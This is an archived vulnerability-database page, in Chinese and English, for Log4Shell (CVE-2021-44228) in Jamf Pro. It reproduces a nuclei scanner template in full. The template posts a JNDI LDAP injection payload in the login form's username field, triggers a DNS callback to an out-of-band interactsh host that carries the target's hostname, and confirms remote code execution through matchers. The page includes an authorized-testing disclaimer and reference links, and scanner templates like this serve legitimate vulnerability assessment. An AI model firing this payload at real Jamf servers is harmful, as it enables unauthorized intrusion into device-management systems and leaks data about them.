---
title: 'jamf-pro-log4j-rce: JamF Pro - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: jamf-pro
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/log4j/jamf-pro-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/VZTvg2VsWBcu46P9xJR2ctBNmOsadSWEUXXhO0w22xg1_okSFKGK0PcoWovU5MJtoQ6BOgu6_whQOqFDkSc4ZRHwCpGsoL0s1nLaBy0G08A9IrY51r6cQAY
references:
- https://www.jamf.com/blog/protect-your-organization-against-log4j-java-based-exploit/
- https://macmule.com/2021/12/11/jamf-pro-and-log4shell-cve-2021-44228/
- https://derflounder.wordpress.com/2021/12/13/remediating-log4shell-on-jamf-pro/
- https://s4e.io/tools/jamf-pro-remote-code-execution
- https://community.jamf.com/t5/jamf-pro/jamf-pro-10-34-1-release-now-available/td-p/253854
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-pro-log4j-rce.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/jamf-pro-log4j-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.lunasec.io/docs/blog/log4j-zero-day/
- https://community.jamf.com/general-discussions-2/rce-0-day-exploit-found-in-log4j-26190
---

# jamf-pro-log4j-rce: JamF Pro - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VZTvg2VsWBcu46P9xJR2ctBNmOsadSWEUXXhO0w22xg1_okSFKGK0PcoWovU5MJtoQ6BOgu6_whQOqFDkSc4ZRHwCpGsoL0s1nLaBy0G08A9IrY51r6cQAY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jamf-pro
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JamF is susceptible to Lof4j JNDI remote code execution. JamF is the industry standard when it comes to the management of iOS devices (iPhones and iPads), macOS computers (MacBooks, iMacs, etc.), and tvOS devices (Apple TV).

## PoC

```yaml
id: jamf-pro-log4j-rce

info:
  name: JamF Pro - Remote Code Execution (Apache Log4j)
  author: DhiyaneshDK,pdteam
  severity: critical
  description: |
    JamF is susceptible to Lof4j JNDI remote code execution. JamF is the industry standard when it comes to the management of iOS devices (iPhones and iPads), macOS computers (MacBooks, iMacs, etc.), and tvOS devices (Apple TV).
  reference:
    - https://github.com/random-robbie/jamf-log4j
    - https://docs.jamf.com/technical-articles/Mitigating_the_Apache_Log4j_2_Vulnerability.html
    - https://community.connection.com/what-is-jamf/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Jamf Pro"
  tags: cve,cve2021,rce,jndi,log4j,jamf,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded

        username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/test}&password=

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>Jamf Pro Login</title>"

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 490a00463044022070c6c2400a4da8b15295aaceb3bfb6f7bfdf86208cd581d1af1c7b3ce44afdf9022041ef70e34d1152df44afc80b8a0971f67fb72fafe14f58543b65efbde935dc64:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jamf-pro-log4j-rce-jamf-pro-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_jamf-pro-log4j-rce-jamf-pro-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/log4j/jamf-pro-log4j-rce.yaml
- https://www.jamf.com/blog/protect-your-organization-against-log4j-java-based-exploit/
- https://macmule.com/2021/12/11/jamf-pro-and-log4shell-cve-2021-44228/
- https://derflounder.wordpress.com/2021/12/13/remediating-log4shell-on-jamf-pro/
- https://s4e.io/tools/jamf-pro-remote-code-execution
- https://community.jamf.com/t5/jamf-pro/jamf-pro-10-34-1-release-now-available/td-p/253854
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-pro-log4j-rce.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/jamf-pro-log4j-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.lunasec.io/docs/blog/log4j-zero-day/
- https://community.jamf.com/general-discussions-2/rce-0-day-exploit-found-in-log4j-26190
